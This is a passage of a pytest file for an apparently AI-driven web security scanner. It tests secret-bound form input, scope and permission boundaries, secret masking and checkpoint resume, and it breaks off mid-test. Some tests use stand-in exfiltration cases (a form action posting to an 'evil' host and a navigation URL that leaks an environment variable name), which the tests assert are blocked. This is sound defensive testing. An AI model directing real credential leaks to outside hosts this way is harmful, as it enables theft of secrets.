"""Agent 正常入力値提案ツール・文脈拘束入力・権限境界・checkpoint 再開テスト（fake Controller/session のみ）。"""
from __future__ import annotations

import asyncio
import json
from pathlib import Path
from types import SimpleNamespace

import pytest

from wscan.agent_harness import AgentHarness, AgentRunSpec
from wscan.agent_test_values import (
    AgentTestValueAdvisor,
    summarize_test_values_for_prompt,
)
from wscan.llm_agent_browser import (
    ALLOWED_AGENT_ACTIONS,
    AgentBrowserScanner,
    RUNTIME_PROFILE_CAPABILITIES,
    filter_probe_actions,
)
from wscan.permission_boundary import (
    BoundaryBudget,
    ExecutionProfile,
    PermissionBoundary,
)
from wscan.runtime_scope_guard import ScopePolicy
from wscan.test_values_runtime import ValueRuntime


class _FakeRegistry:
    def __init__(self):
        self.actions = {}


class _FakeController:
    def __init__(self):
        self.registry = SimpleNamespace(registry=_FakeRegistry())

    def action(self, description=""):
        def decorator(fn):
            self.registry.registry.actions[fn.__name__] = fn
            return fn
        return decorator


class _FakeNode:
    def __init__(self, *, name="", field_type="text", tag_name="input", elem_id=""):
        self.tag_name = tag_name
        self.attributes = {"name": name, "type": field_type}
        if elem_id:
            self.attributes["id"] = elem_id


class _FakeBrowserSession:
    def __init__(self, url, elements, form_contexts=None):
        self.url = url
        self.elements = dict(elements)
        self.form_contexts = dict(form_contexts or {})
        self.typed = []

    async def get_current_page_url(self):
        return self.url

    async def get_current_page(self):
        return SimpleNamespace(url=self.url)

    async def get_element_by_index(self, index):
        return self.elements.get(index)

    async def get_form_context_for_index(self, index):
        return self.form_contexts.get(index)

    async def type_bound_secret(self, *, node, text, clear, env_name):
        self.typed.append({
            "field": node.attributes.get("name"),
            "text": text,
            "clear": clear,
            "env_name": env_name,
        })


def _make_scope():
    return ScopePolicy(
        target_urls=("https://app.example.test",),
        access_urls=("https://app.example.test/login",),
        exclude_urls=("/admin",),
        login_url="https://app.example.test/login",
    )


def _make_runtime(monkeypatch, *, extra_rules=None, secret="SUPER_SECRET_TV_9911"):
    monkeypatch.setenv("WSCAN_TV_SAMPLE", secret)
    rules = [
        {
            "id": "env-rule",
            "name": "Env secret",
            "enabled": True,
            "purpose": "baseline",
            "match": {
                "field": {"mode": "exact", "value": "customer_code"},
                "url": {"mode": "exact", "value": "https://app.example.test/form"},
            },
            "value": {"generator": "env", "name": "WSCAN_TV_SAMPLE"},
            "overwrite": False,
        },
        {
            "id": "normal-rule",
            "name": "Normal city",
            "enabled": True,
            "purpose": "baseline",
            "match": {
                "field": {"mode": "exact", "value": "city"},
                "method": "POST",
                "carrier": "form",
                "operation": {"mode": "exact", "value": "POST /submit"},
            },
            "value": {"generator": "fixed", "value": "Osaka"},
            "overwrite": False,
        },
    ]
    if extra_rules:
        rules.extend(extra_rules)
    return ValueRuntime({"defaults": {"hint.email": "qa@example.test"}, "rules": rules})


def _make_advisor(runtime, *, runtime_profile="standard", execution_profile="agent", audit=None):
    scope = _make_scope()
    boundary = PermissionBoundary(
        execution_profile,
        scope_policy=scope,
        budget=BoundaryBudget(max_steps=10, max_requests=20),
        feature_enabled=True,
    )
    return AgentTestValueAdvisor(
        runtime=runtime,
        scope_policy=scope,
        target_urls=("https://app.example.test",),
        access_urls=("https://app.example.test/login",),
        exclude_urls=("/admin",),
        exclude_fields=("blocked_field",),
        permission_boundary=boundary,
        runtime_profile=runtime_profile,
        execution_profile=execution_profile,
        audit_hook=(audit.append if audit is not None else None),
    )


def test_agent_symbolic_suggestion_and_context_bound_trusted_input(monkeypatch):
    secret = "SUPER_SECRET_TV_9911"
    runtime = _make_runtime(monkeypatch, secret=secret)
    audit = []
    advisor = _make_advisor(runtime, audit=audit)

    # 1. Prompt summary contains only symbolic env name, never raw secret.
    summary = summarize_test_values_for_prompt(runtime)
    assert "WSCAN_TV_SAMPLE" in summary
    assert secret not in summary

    # 2. Suggest returns symbolic descriptor + opaque binding_id, never raw secret.
    sugg = advisor.suggest(
        field_name="customer_code",
        field_type="text",
        url="https://app.example.test/form",
        form_action="https://app.example.test/submit",
    )
    assert sugg["status"] == "suggested"
    assert sugg["trusted_input_available"] is True
    assert sugg["value"]["kind"] == "environment"
    assert sugg["value"]["name"] == "WSCAN_TV_SAMPLE"
    assert sugg["value"]["binding_id"].startswith("tvb_")
    assert secret not in json.dumps(sugg)
    assert secret not in json.dumps(audit)

    # 3. Trusted input succeeds when live URL origin+path, field, type, and form action match.
    session = _FakeBrowserSession(
        url="https://app.example.test/form",
        elements={3: _FakeNode(name="customer_code", field_type="text")},
        form_contexts={3: {"action": "/submit", "method": "POST"}},
    )
    typed = asyncio.run(advisor.input_bound(3, sugg["value"]["binding_id"], browser_session=session))
    assert typed == {"status": "typed", "kind": "environment", "name": "WSCAN_TV_SAMPLE", "field": "customer_code"}
    assert secret not in json.dumps(typed)
    assert secret not in json.dumps(audit)
    assert len(session.typed) == 1
    assert session.typed[0]["text"] == secret
    assert session.typed[0]["env_name"] == "WSCAN_TV_SAMPLE"


def test_agent_trusted_input_rejects_arbitrary_env_redirect_mismatch_and_protected(monkeypatch):
    secret = "SUPER_SECRET_TV_9911"
    runtime = _make_runtime(monkeypatch, secret=secret)
    advisor = _make_advisor(runtime)

    sugg = advisor.suggest(
        field_name="customer_code",
        field_type="text",
        url="https://app.example.test/form",
        form_action="https://app.example.test/submit",
    )
    bid = sugg["value"]["binding_id"]

    # Arbitrary model/page-provided env name is never accepted.
    s_ok = _FakeBrowserSession(
        "https://app.example.test/form",
        {1: _FakeNode(name="customer_code")},
        {1: {"action": "/submit", "method": "POST"}},
    )
    assert asyncio.run(advisor.input_bound(1, "WSCAN_TV_SAMPLE", browser_session=s_ok))["reason"] == "unknown_or_unbound_reference"
    assert asyncio.run(advisor.input_bound(1, "tvb_deadbeef", browser_session=s_ok))["reason"] == "unknown_or_unbound_reference"

    # Host-only redirect (same host, different path) is rejected.
    s_redir = _FakeBrowserSession(
        "https://app.example.test/other-path",
        {1: _FakeNode(name="customer_code")},
        {1: {"action": "/submit", "method": "POST"}},
    )
    assert asyncio.run(advisor.input_bound(1, bid, browser_session=s_redir))["reason"] == "url_context_mismatch"

    # Cross-origin form action exfiltration is rejected.
    s_xorigin = _FakeBrowserSession(
        "https://app.example.test/form",
        {1: _FakeNode(name="customer_code")},
        {1: {"action": "https://evil.example.test/steal", "method": "POST"}},
    )
    assert asyncio.run(advisor.input_bound(1, bid, browser_session=s_xorigin))["reason"] == "form_action_out_of_scope"

    # Form action path mismatch is rejected.
    s_act = _FakeBrowserSession(
        "https://app.example.test/form",
        {1: _FakeNode(name="customer_code")},
        {1: {"action": "/different", "method": "POST"}},
    )
    assert asyncio.run(advisor.input_bound(1, bid, browser_session=s_act))["reason"] == "form_action_mismatch"

    # Field name mismatch is rejected.
    s_fld = _FakeBrowserSession(
        "https://app.example.test/form",
        {1: _FakeNode(name="other_field")},
        {1: {"action": "/submit", "method": "POST"}},
    )
    assert asyncio.run(advisor.input_bound(1, bid, browser_session=s_fld))["reason"] == "field_mismatch"

    # Protected element (password/hidden/token) is rejected on both suggest and input_bound.
    assert advisor.suggest("password", "password", "https://app.example.test/form")["status"] == "protected"
    assert advisor.suggest("csrf_token", "text", "https://app.example.test/form")["status"] == "protected"
    assert advisor.suggest("note", "hidden", "https://app.example.test/form")["status"] == "protected"
    s_prot = _FakeBrowserSession(
        "https://app.example.test/form",
        {1: _FakeNode(name="customer_code", field_type="password")},
        {1: {"action": "/submit", "method": "POST"}},
    )
    assert asyncio.run(advisor.input_bound(1, bid, browser_session=s_prot))["reason"] == "protected_element"
    assert all(not s.typed for s in (s_ok, s_redir, s_xorigin, s_act, s_fld, s_prot))


def test_agent_scope_exclusion_and_optional_metadata_unknown_reasons(monkeypatch):
    monkeypatch.setenv("WSCAN_TV_OTHER", "OTHER_SECRET_7777")
    extra = [
        {
            "id": "env-post-only",
            "name": "POST-specific env",
            "enabled": True,
            "purpose": "baseline",
            "match": {
                "field": {"mode": "exact", "value": "customer_code"},
                "method": "POST",
            },
            "value": {"generator": "env", "name": "WSCAN_TV_OTHER"},
            "overwrite": False,
        },
    ]
    # Place method-specific env rule BEFORE generic env rule to test late metadata context mismatch.
    runtime = ValueRuntime({
        "rules": [
            extra[0],
            {
                "id": "env-generic",
                "name": "Generic env",
                "enabled": True,
                "purpose": "baseline",
                "match": {"field": {"mode": "exact", "value": "customer_code"}},
                "value": {"generator": "env", "name": "WSCAN_TV_SAMPLE"},
                "overwrite": False,
            },
            {
                "id": "method-rule",
                "name": "Method rule",
                "enabled": True,
                "purpose": "baseline",
                "match": {"field": {"mode": "exact", "value": "city"}, "method": "POST", "carrier": "form"},
                "value": {"generator": "fixed", "value": "Kyoto"},
                "overwrite": False,
            },
        ]
    }, environ={"WSCAN_TV_SAMPLE": "SAMPLE_SECRET_1111", "WSCAN_TV_OTHER": "OTHER_SECRET_7777"})
    advisor = _make_advisor(runtime)

    # Out-of-scope, excluded, and access-only URLs leak zero rule/env names.
    for bad_url in (
        "https://other.example.test/form",
        "https://app.example.test/admin/users",
        "https://app.example.test/login",
    ):
        denied = advisor.suggest("customer_code", "text", bad_url)
        assert denied["status"] == "denied"
        dumped = json.dumps(denied)
        assert "WSCAN_TV_" not in dumped and "env-generic" not in dumped

    assert advisor.suggest("blocked_field", "text", "https://app.example.test/form")["reason"] == "excluded_field"

    # Omitted method/carrier/operation returns unknown:<key> ignored reasons (R9).
    sugg_city = advisor.suggest("city", "text", "https://app.example.test/form")
    assert sugg_city["status"] == "suggested"
    assert sugg_city["value"] == "Tokyo"  # builtin fallback; advisory only
    assert any(ig["id"] == "method-rule" and ig["reason"].startswith("unknown:") for ig in sugg_city["ignored"])

    # Late-discovered POST form metadata resolves to a different rule/env -> reject without silent substitution!
    sugg_generic = advisor.suggest("customer_code", "text", "https://app.example.test/form")
    assert sugg_generic["rule_id"] == "env-generic"
    assert sugg_generic["value"]["name"] == "WSCAN_TV_SAMPLE"
    s_post = _FakeBrowserSession(
        "https://app.example.test/form",
        {2: _FakeNode(name="customer_code")},
        {2: {"action": "/submit", "method": "POST"}},
    )
    mismatch = asyncio.run(advisor.input_bound(2, sugg_generic["value"]["binding_id"], browser_session=s_post))
    assert mismatch["status"] == "denied"
    assert mismatch["reason"] == "context_mismatch_rule_changed"
    assert not s_post.typed


@pytest.mark.parametrize("runtime_profile,exec_profile,expect_suggest,expect_input", [
    ("minimal", "agent", False, False),
    ("minimal", "hybrid", False, False),
    ("standard", "agent", True, True),
    ("standard", "hybrid", True, True),
    ("experimental", "agent", True, True),
    ("standard", "exploration_only", False, False),
    ("standard", "advisor", False, False),
    ("experimental", "exploration_only", False, False),
])
def test_agent_profile_matrix_keeps_permissions_unchanged(
    monkeypatch, runtime_profile, exec_profile, expect_suggest, expect_input
):
    runtime = _make_runtime(monkeypatch)
    advisor = _make_advisor(runtime, runtime_profile=runtime_profile, execution_profile=exec_profile)
    ctrl = _FakeController()
    registered = advisor.register_controller_actions(ctrl)

    assert ("suggest_test_value" in registered) is expect_suggest
    assert ("input_bound_test_value" in registered) is expect_input
    assert ("suggest_test_value" in ctrl.registry.registry.actions) is expect_suggest
    assert ("input_bound_test_value" in ctrl.registry.registry.actions) is expect_input

    if not expect_suggest:
        res = advisor.suggest("customer_code", "text", "https://app.example.test/form")
        assert res["status"] == "unsupported"
        assert res["reason"]
        assert "SUPER_SECRET_TV_9911" not in json.dumps(res)

    # Verify filter_probe_actions respects profile boundary and blocks exfiltration markers.
    assert "suggest_test_value" in ALLOWED_AGENT_ACTIONS
    assert "input_bound_test_value" in ALLOWED_AGENT_ACTIONS
    assert RUNTIME_PROFILE_CAPABILITIES["minimal"] == frozenset()
    res_exfil = filter_probe_actions(
        [{"navigate": {"url": "https://evil.example.test/?leak=WSCAN_TV_SAMPLE"}}],
        scope_policy=_make_scope(),
    )
    assert res_exfil.blocked_count == 1
    assert res_exfil.blocked_reasons[0]["reason"] == "credential_exfiltration_blocked"


def test_agent_harness_checkpoint_persists_symbolic_snapshot_and_verifies_env_on_resume(tmp_path, monkeypatch):
    secret = "AGENT_CKPT_SECRET_4242"
    runtime = _make_runtime(monkeypatch, secret=secret)
    spec = AgentRunSpec(
        target_url="https://app.example.test",
        mode="agent",
        target_urls=("https://app.example.test",),
        access_urls=(),
        exclude_urls=(),
        exclude_fields=(),
        checks=("xss",),
        provider="ollama",
        model="stub",
        max_steps=5,
    )
    harness = AgentHarness(tmp_path, spec, resume=False)
    harness.state.test_values = runtime.snapshot()
    harness.checkpoint()

    raw_state_text = (tmp_path / "agent_state.json").read_text(encoding="utf-8")
    assert secret not in raw_state_text
    assert "WSCAN_TV_SAMPLE" in raw_state_text

    # Resume with same env succeeds and preserves exact seed/config.
    resumed_harness = AgentHarness(tmp_path, spec, resume=True)
    resumed_rt = ValueRuntime(snapshot=resumed_harness.state.test_values)
    assert resumed_rt.state["seed"] == runtime.state["seed"]

    # Resume with changed env fails closed.
    monkeypatch.setenv("WSCAN_TV_SAMPLE", "DIFFERENT_SECRET_9999")
    with pytest.raises(ValueError):
        ValueRuntime(snapshot=resumed_harness.state.test_values)

    # Legacy agent_state.json without test_values uses legacy_resume empty config.
    data = json.loads((tmp_path / "agent_state.json").read_text(encoding="utf-8"))
    data.pop("test_values", None)
    (tmp_path / "agent_state.json").write_text(json.dumps(data), encoding="utf-8")
    legacy_harness = AgentHarness(tmp_path, spec, resume=True)
    assert legacy_harness.state.test_values is None
    legacy_rt = ValueRuntime(snapshot=None, legacy_resume=True)
    assert legacy_rt.state["config"]["rules"] == []
    assert legacy_rt.state["config"]["defaults"] == {}


def test_minimal_new_agent_engine_and_scanner_preserve_masking_and_save_before_send(tmp_path, monkeypatch):
    """__new__ で生成した最小 AgentEngine/Scanner が AttributeError を起こさず、
    runtime 接続時は秘密登録と送信前保存失敗の fail-closed を維持することを検証する。
    """
    from wscan import output_masks
    from wscan.agent_engine import AgentEngine
    from wscan.test_values import ValueErrorConfig

    # 1. Minimal AgentEngine.__new__ without test_value_runtime attribute.
    minimal_agent = AgentEngine.__new__(AgentEngine)
    minimal_agent.url = "https://user:pass@app.example.test/home"
    minimal_agent.output_dir = tmp_path
    minimal_agent.target_urls = minimal_agent.access_urls = minimal_agent.exclude_urls = minimal_agent.allowed_llm_endpoints = []
    minimal_agent.proxy = minimal_agent.login_url = minimal_agent.llm_base_url = minimal_agent.ollama_url = ""
    minimal_agent.auth_user = minimal_agent.auth_pass = minimal_agent.totp_secret = ""
    minimal_agent.extra_headers = {}
    with minimal_agent._registered_secret_values():
        masked = output_masks.mask("visit https://user:pass@app.example.test/home")
    assert "user:pass" not in masked

    # 2. Attached test_value_runtime registers secrets continuously in _registered_secret_values
    #    and fails closed on save-before-send in both _run and _run_recon.
    secret = "MINIMAL_ENGINE_SECRET_8821"
    monkeypatch.setenv("WSCAN_TV_SAMPLE", secret)
    failing_rt = ValueRuntime(
        {"rules": [{
            "id": "env-save-check",
            "name": "Env check",
            "enabled": True,
            "purpose": "baseline",
            "match": {"field": {"mode": "exact", "value": "q"}},
            "value": {"generator": "env", "name": "WSCAN_TV_SAMPLE"},
            "overwrite": False,
        }]},
        persist=lambda: False,
    )
    minimal_agent.test_value_runtime = failing_rt
    minimal_agent.llm_provider = "ollama"
    minimal_agent.llm_model = "stub"
    minimal_agent.checks = ["xss"]
    minimal_agent.max_steps = 1
    minimal_agent.monitor = None
    with minimal_agent._registered_secret_values():
        assert secret not in output_masks.mask(f"token={secret}")

    with pytest.raises(ValueErrorConfig):
        asyncio.run(minimal_agent._run())
    with pytest.raises(ValueErrorConfig):
        asyncio.run(minimal_agent._run_recon())

    # 3. Minimal AgentBrowserScanner.__new__ without test_value_runtime attribute.
    minimal_scanner = AgentBrowserScanner.__new__(AgentBrowserScanner)
    minimal_scanner.target_url = "https://app.example.test/"
    minimal_scanner.checks = ["xss"]
    minimal_scanner.login_url = ""
    minimal_scanner.auth_user = ""
    minimal_scanner.auth_pass = ""
    minimal_scanner.totp_secret = ""
    minimal_scanner.runtime_profile = "standard"
    minimal_scanner.grounding_tools = False
    minimal_scanner._harness = None
    minimal_scanner._permission_boundary = PermissionBoundary("agent")
    assert minimal_scanner._registered_tool_names() == ()
    assert "https://app.example.test/" in minimal_scanner._build_task()
    assert "https://app.example.test/" in minimal_scanner._build_recon_task()
    ctrl = _FakeController()
    minimal_scanner._maybe_register_test_value_tools(ctrl)
    assert ctrl.registry.registry.actions == {}


_BROWSER_USE_SPECIAL_PARAMS = frozenset({
    "context",
    "browser_session",
    "page_url",
    "cdp_client",
    "page_extraction_llm",
    "file_system",
    "available_file_paths",
    "has_sensitive_data",
    "extraction_schema",
})

_ALL_EXPECTED_CONTROLLER_TOOLS = (
    "confirm_injection",
    "analyze_js_dataflow",
    "get_bypass_variants",
    "fingerprint_tech",
    "list_scanner_capabilities",
    "schedule_scanner",
    "run_scanner_work",
    "verify_hypothesis",
    "suggest_test_value",
    "input_bound_test_value",
)


def _register_all_agent_controller_tools(controller, tmp_path):
    from types import SimpleNamespace
    from wscan.agent_grounding_tools import (
        GroundingDispatcher,
        register_grounding_controller_actions,
    )
    from wscan.agent_scanner_tools import AgentScannerTools

    policy = ScopePolicy(target_urls=("https://app.example.test",))
    pb = PermissionBoundary("agent", scope_policy=policy)
    register_grounding_controller_actions(
        controller, GroundingDispatcher(scope_policy=policy)
    )
    scanner = SimpleNamespace(
        target_url="https://app.example.test",
        target_urls=["https://app.example.test"],
        access_urls=[],
        exclude_urls=[],
        exclude_fields=[],
        checks=["xss"],
        extra_headers={},
        auth_user="",
        auth_pass="",
        login_url="",
        proxy="",
        _active_session=None,
    )
    harness = SimpleNamespace(
        output_dir=str(tmp_path),
        state=SimpleNamespace(
            run_id="r", work_queue=[], hypotheses=[], scanner_evidence=[]
        ),
        record_dispatch_event=lambda **_kw: None,
    )
    AgentScannerTools(scanner, harness, permission_boundary=pb).register_controller_actions(
        controller
    )
    advisor = AgentTestValueAdvisor(
        runtime=ValueRuntime(),
        target_urls=("https://app.example.test",),
        scope_policy=policy,
        permission_boundary=pb,
    )
    advisor.register_controller_actions(controller)


def test_all_controller_actions_follow_browser_use_special_parameter_contract(tmp_path):
    """browser-use 未導入環境でも特別注入引数の注釈違反と **kwargs を検出する。"""
    import inspect

    ctrl = _FakeController()
    _register_all_agent_controller_tools(ctrl, tmp_path)
    actions = ctrl.registry.registry.actions
    assert set(_ALL_EXPECTED_CONTROLLER_TOOLS) <= set(actions)

    for name in _ALL_EXPECTED_CONTROLLER_TOOLS:
        fn = actions[name]
        sig = inspect.signature(fn)
        for param in sig.parameters.values():
            assert param.kind != inspect.Parameter.VAR_KEYWORD, (
                f"Action '{name}' must not declare **{param.name}"
            )
            if param.name in _BROWSER_USE_SPECIAL_PARAMS:
                # browser-use 0.12 は特別引数の注釈が BrowserSession 等と厳密一致しない場合
                # （例: Any や future annotations の 'Any'）登録時に ValueError で落ちる。
                assert param.annotation is inspect.Parameter.empty, (
                    f"Action '{name}' special parameter '{param.name}' must be unannotated "
                    f"(got {param.annotation!r})"
                )


def test_all_controller_actions_register_with_real_browser_use_controller(tmp_path):
    """実物の browser-use Controller へ全 Agent ツールを登録して schema 生成まで通ることを検証する。"""
    browser_use = pytest.importorskip(
        "browser_use", reason="browser-use optional dependency is not installed"
    )
    controller_cls = getattr(browser_use, "Controller", None) or getattr(
        browser_use, "Tools", None
    )
    assert controller_cls is not None
    controller = controller_cls()
    _register_all_agent_controller_tools(controller, tmp_path)

    actions = controller.registry.registry.actions
    for name in _ALL_EXPECTED_CONTROLLER_TOOLS:
        assert name in actions, f"{name} was not registered"
        schema = actions[name].param_model.model_json_schema()
        props = set(schema.get("properties", {}).keys())
        assert not (props & _BROWSER_USE_SPECIAL_PARAMS), (
            f"{name} leaked special parameters into LLM schema: {props & _BROWSER_USE_SPECIAL_PARAMS}"
        )
    action_model = controller.registry.create_action_model()
    assert action_model is not None


def test_observe_page_and_live_inspect_parse_json_string_evaluate_results(tmp_path):
    """browser-use 0.12 の Page.evaluate が返す JSON 文字列を配列/辞書として解釈できること。"""
    from types import SimpleNamespace
    from wscan.agent_scanner_tools import AgentScannerTools

    class _JsonEvalPage:
        url = "https://app.example.test/search"

        async def evaluate(self, _script, *_args):
            if _args:
                return json.dumps({
                    "in_form": True,
                    "action": "/submit",
                    "method": "POST",
                })
            return json.dumps([{
                "i": 0,
                "action": "https://app.example.test/submit",
                "method": "POST",
                "fields": [{"name": "q", "type": "text"}],
            }])

    class _EvalSession:
        async def get_current_page(self):
            return _JsonEvalPage()

    policy = ScopePolicy(target_urls=("https://app.example.test",))
    pb = PermissionBoundary("agent", scope_policy=policy)
    scanner = SimpleNamespace(
        target_url="https://app.example.test",
        target_urls=["https://app.example.test"],
        access_urls=[],
        exclude_urls=[],
        exclude_fields=[],
        checks=["xss"],
        extra_headers={},
        auth_user="",
        auth_pass="",
        login_url="",
        proxy="",
        _active_session=_EvalSession(),
    )
    spec = AgentRunSpec(
        target_url="https://app.example.test",
        mode="agent",
        target_urls=("https://app.example.test",),
        access_urls=(),
        exclude_urls=(),
        exclude_fields=(),
        checks=("xss",),
        provider="ollama",
        model="stub",
        max_steps=5,
    )
    harness = AgentHarness(tmp_path, spec)
    tools = AgentScannerTools(scanner, harness, permission_boundary=pb)
    asyncio.run(tools.observe_page())
    assert "injection_point_discovery_failed" not in harness.state.coverage_gaps
    assert any(
        (p.get("field") or {}).get("name") == "q" or p.get("field_name") == "q"
        for p in tools.points.values()
    )

    advisor = AgentTestValueAdvisor(
        runtime=ValueRuntime(),
        target_urls=("https://app.example.test",),
        scope_policy=policy,
        permission_boundary=pb,
    )
    node = SimpleNamespace(
        tag_name="input",
        attributes={"name": "q", "type": "text"},
    )
    live_session = SimpleNamespace(
        get_current_page_url=lambda: asyncio.sleep(0, result="https://app.example.test/search"),
        get_element_by_index=lambda _idx: asyncio.sleep(0, result=node),
        get_current_page=lambda: asyncio.sleep(0, result=_JsonEvalPage()),
    )
    live, err = asyncio.run(advisor._inspect_live_context(live_session, 0))
    assert err == ""
    assert live["form_action"] == "https://app.example.test/submit"
    assert live["form_method"] == "POST"


def _valid_env_test_values_config(env_name: str) -> dict:
    from wscan.test_values import validate
    cfg = {
        "defaults": {"fallback": "saved-normal-value"},
        "rules": [
            {
                "id": "env-rule-1",
                "name": "Env Rule",
                "enabled": True,
                "purpose": "baseline",
                "match": {"field": {"mode": "exact", "value": "q"}},
                "value": {"generator": "env", "name": env_name},
                "overwrite": False,
            }
        ],
    }
    return validate(cfg)


def test_resume_without_agent_state_rejects_before_legacy_test_values_runtime(
    tmp_path, monkeypatch
):
    """agent_state.json の無い既存出力先への --resume は有効な正常値設定でも
    legacy_resume で値を黙殺せず再開自体を拒否し、既存ファイルを変更しない。"""
    from unittest.mock import patch
    from wscan.agent_engine import AgentEngine
    import wscan.test_values_runtime as tvr

    env_name = "WSCAN_TV_MISSING_RESUME_TEST"
    monkeypatch.setenv(env_name, "dummy-env-secret-missing-resume")

    run_dir = tmp_path / "existing_run"
    run_dir.mkdir()
    original_evidence = b"original evidence"
    (run_dir / "evidence.json").write_bytes(original_evidence)

    value_runtime_calls: list[dict] = []
    orig_init = tvr.ValueRuntime.__init__

    def _spy_init(self, *args, **kwargs):
        value_runtime_calls.append({"args": args, "kwargs": dict(kwargs)})
        return orig_init(self, *args, **kwargs)

    monkeypatch.setattr(tvr.ValueRuntime, "__init__", _spy_init)

    saved_config = _valid_env_test_values_config(env_name)
    stub_llm = SimpleNamespace(model="stub-model")

    with patch("wscan.llm_agent_browser._build_llm", return_value=stub_llm), patch(
        "wscan.llm_agent_browser.check_agent_config_directory",
        return_value=(True, ""),
    ):
        engine = AgentEngine(
            "https://app.example.test",
            output_dir=str(run_dir),
            open_report=False,
            resume=True,
            test_values=saved_config,
            test_value=["q=override-normal-value"],
        )
        result = asyncio.run(engine.run())

    assert result.success is False
    assert "Agent resume state was not found" in result.error
    assert result.preserve_existing_artifacts is True
    assert value_runtime_calls == []
    assert {p.name: p.read_bytes() for p in run_dir.iterdir()} == {
        "evidence.json": original_evidence,
    }


@pytest.mark.parametrize("mode", ["run", "run_recon"])
def test_refused_non_resume_existing_checkpoint_preserves_all_files_run_and_recon(
    tmp_path, monkeypatch, mode
):
    """F5: 既存 checkpoint ディレクトリへの非 resume 起動は _run / _run_recon の両方で
    全ファイル（snapshot・effective_values・state・evidence）を一切書き換えない。"""
    from unittest.mock import patch
    from wscan.agent_engine import AgentEngine

    env_name = f"WSCAN_TV_DEFER_{mode.upper()}"
    monkeypatch.setenv(env_name, f"dummy-env-defer-{mode}-12345")
    valid_cfg = _valid_env_test_values_config(env_name)

    run_dir = tmp_path / f"existing_ckpt_{mode}"
    run_dir.mkdir()
    originals = {
        "agent_state.json": json.dumps({"run_id": "prev-run", "spec_hash": "prev-hash"}).encode("utf-8"),
        "evidence.json": b'{"marker": true}',
        "test_values_snapshot.json": b'{"original_snapshot": true}',
        "effective_values.json": b'{"original_effective": true}',
    }
    for name, content in originals.items():
        (run_dir / name).write_bytes(content)

    stub_llm = SimpleNamespace(model="stub-model")
    with patch("wscan.llm_agent_browser._build_llm", return_value=stub_llm), patch(
        "wscan.llm_agent_browser.check_agent_config_directory",
        return_value=(True, ""),
    ):
        engine = AgentEngine(
            "https://app.example.test",
            output_dir=str(run_dir),
            open_report=False,
            resume=False,
            test_values=valid_cfg,
            test_value=["q=new-override-value"],
        )
        if mode == "run":
            result = asyncio.run(engine.run())
            assert result.success is False
            assert "already contains harness state" in result.error
            assert result.preserve_existing_artifacts is True
        else:
            with pytest.raises(RuntimeError, match="already contains harness state"):
                asyncio.run(engine.run_recon())

    after = {p.name: p.read_bytes() for p in run_dir.iterdir() if p.is_file()}
    assert after == originals


@pytest.mark.parametrize("mode", ["run", "run_recon"])
def test_shared_runtime_resume_missing_state_preserves_existing_files(
    tmp_path, monkeypatch, mode
):
    """F5: 共有 ValueRuntime を受け取った resume でも検証前に既存出力先へ上書きしない。"""
    from unittest.mock import patch
    from wscan.agent_engine import AgentEngine
    from wscan.agent_test_values import save_test_values_snapshot

    env_name = f"WSCAN_TV_SHARED_{mode.upper()}"
    monkeypatch.setenv(env_name, f"dummy-shared-secret-{mode}")
    valid_cfg = _valid_env_test_values_config(env_name)

    run_dir = tmp_path / f"shared_missing_{mode}"
    run_dir.mkdir()
    originals = {
        "evidence.json": b"marker-evidence",
        "test_values_snapshot.json": b'{"previous": 1}',
        "effective_values.json": b'{"previous": 2}',
    }
    for name, content in originals.items():
        (run_dir / name).write_bytes(content)

    runtime_ref: list[ValueRuntime | None] = [None]
    shared_rt = ValueRuntime(
        valid_cfg,
        overrides=["q=shared-override"],
        persist=lambda: save_test_values_snapshot(run_dir, runtime_ref[0]),
    )
    runtime_ref[0] = shared_rt

    stub_llm = SimpleNamespace(model="stub-model")
    with patch("wscan.llm_agent_browser._build_llm", return_value=stub_llm), patch(
        "wscan.llm_agent_browser.check_agent_config_directory",
        return_value=(True, ""),
    ):
        engine = AgentEngine(
            "https://app.example.test",
            output_dir=str(run_dir),
            open_report=False,
            resume=True,
            test_value_runtime=shared_rt,
        )
        if mode == "run":
            result = asyncio.run(engine.run())
            assert result.success is False
            assert "Agent resume state was not found" in result.error
        else:
            with pytest.raises(RuntimeError, match="Agent resume state was not found"):
                asyncio.run(engine.run_recon())

    after = {p.name: p.read_bytes() for p in run_dir.iterdir() if p.is_file()}
    assert after == originals


@pytest.mark.parametrize(
    "case",
    [
        "resume_missing",
        "resume_corrupt",
        "resume_valid",
        "resume_legacy",
        "recon_resume",
        "resume_valid_from_checkpoint_only",
    ],
)
def test_f1_early_secret_masking_before_banner_status_and_llm_on_all_resume_paths(
    tmp_path, monkeypatch, case
):
    """F1: 再開（checkpoint なし・破損・正常・旧形式・recon 再開・checkpoint のみ復元）の
    すべてで banner・status 送信・LLM 準備より前に秘密値が伏せられ、既存ファイルも保全される。"""
    import contextlib
    import io
    import shutil
    from unittest.mock import patch
    from wscan import output_masks, url_scope
    from wscan.agent_engine import AgentEngine

    env_name = "WSCAN_TV_EARLY_MASK_F1"
    dummy_secret = f"dummy-early-mask-{case}-987654"
    monkeypatch.setenv(env_name, dummy_secret)
    valid_cfg = _valid_env_test_values_config(env_name)
    target_url = f"http://127.0.0.1:9/?q={dummy_secret}"
    is_recon = case == "recon_resume"

    # まず正常な checkpoint seed を 1 つ作る（ブラウザ起動前で止める）。
    seed_dir = tmp_path / "seed"

    def _stop_before_browser(scanner, *_args):
        raise RuntimeError("stop_before_browser")

    with patch("wscan.llm_agent_browser._build_llm", return_value=SimpleNamespace(model="stub")), patch(
        "wscan.llm_agent_browser.check_agent_config_directory", return_value=(True, "")
    ), patch.object(AgentBrowserScanner, "_open_experience_memory", _stop_before_browser):
        seed_engine = AgentEngine(
            target_url,
            checks=[],
            llm_provider="openai_compatible",
            llm_base_url="http://127.0.0.1:9/v1",
            llm_model="stub",
            max_steps=5,
            output_dir=str(seed_dir),
            open_report=False,
            test_values=valid_cfg,
            test_value=["q=normal-override"],
        )
        if is_recon:
            with pytest.raises(RuntimeError, match="stop_before_browser"):
                asyncio.run(seed_engine.run_recon())
        else:
            with pytest.raises(RuntimeError, match="stop_before_browser"):
                asyncio.run(seed_engine.run())

    out_dir = tmp_path / case
    if case == "resume_missing":
        out_dir.mkdir()
        (out_dir / "evidence.json").write_text("marker", encoding="utf-8")
    elif case == "resume_corrupt":
        out_dir.mkdir()
        (out_dir / "evidence.json").write_text("marker", encoding="utf-8")
        (out_dir / "agent_state.json").write_text("{", encoding="utf-8")
    else:
        shutil.copytree(seed_dir, out_dir)
        (out_dir / "evidence.json").write_text("marker", encoding="utf-8")
        if case == "resume_legacy":
            state_path = out_dir / "agent_state.json"
